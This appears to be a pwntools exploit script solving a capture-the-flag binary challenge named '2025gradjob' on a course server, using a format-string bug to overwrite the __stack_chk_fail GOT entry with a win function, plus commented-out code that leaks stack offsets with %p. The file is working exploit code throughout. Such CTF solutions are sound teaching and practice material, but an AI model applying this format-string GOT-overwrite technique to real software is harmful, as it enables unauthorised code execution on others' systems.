from pwn import *

host = '6447.lol'
port = '6001'
local = './binaries/2025gradjob/2025gradjob'
# local = './2025gradjob'

# context.log_level = "error"
# for i in range(40):
# 	p = process("./binaries/2025gradjob/2025gradjob")
# 	# p.recvuntil(b'@')
# 	# flag_addr  = p.recvline().strip().split(b' ')[0]
# 	# payload = b'.' * (0x100 - 0x80) + f'%{i}$p...AAAABBBB'.ljust(16, 'h').encode()
# 	# p.sendline(payload);

# 	# p.recvuntil(b'\n\n')
# 	# print(f'{i} '.encode() + p.recv(4096))

# 	p.recvuntil(b'before you.\n')
# 	payload = f'%{i}$p...AAAABBBB'.encode()
# 	p.sendline(payload)
# 	# p.recvuntil(b'improved Bee Movie')

# 	p.recvuntil(b'\x1b[33mBee Movie\x1b[0m.\n')
# 	print(f'{i}'.encode() + p.recvline())
# 	p.close()

p = remote(host, port)
# p = process(local)

WIN = 0x4011d6
stack_chk_fail = 0x404008

p.recvuntil(b'before you.\n')
stack_ptr = 10 + 5

# only write two bytes because 404008 to 404010, 
# anything written from 404010 is for system() got entry
fmt = f'%{0xd6}c%{stack_ptr}$hhn'
fmt += f'%{(0x11 - 0xd6) & 0xff}c%{stack_ptr + 1}$hhn'

print(fmt)
print(len(fmt))
fmt_payload = fmt.ljust(8 * 5, '.').encode()
fmt_dest = p64(stack_chk_fail) + p64(stack_chk_fail + 1)
fmt_payload += fmt_dest

payload = fmt_payload + b'A' * (0x60 - len(fmt_payload))
print(len(payload))
p.sendline(payload)

p.interactive()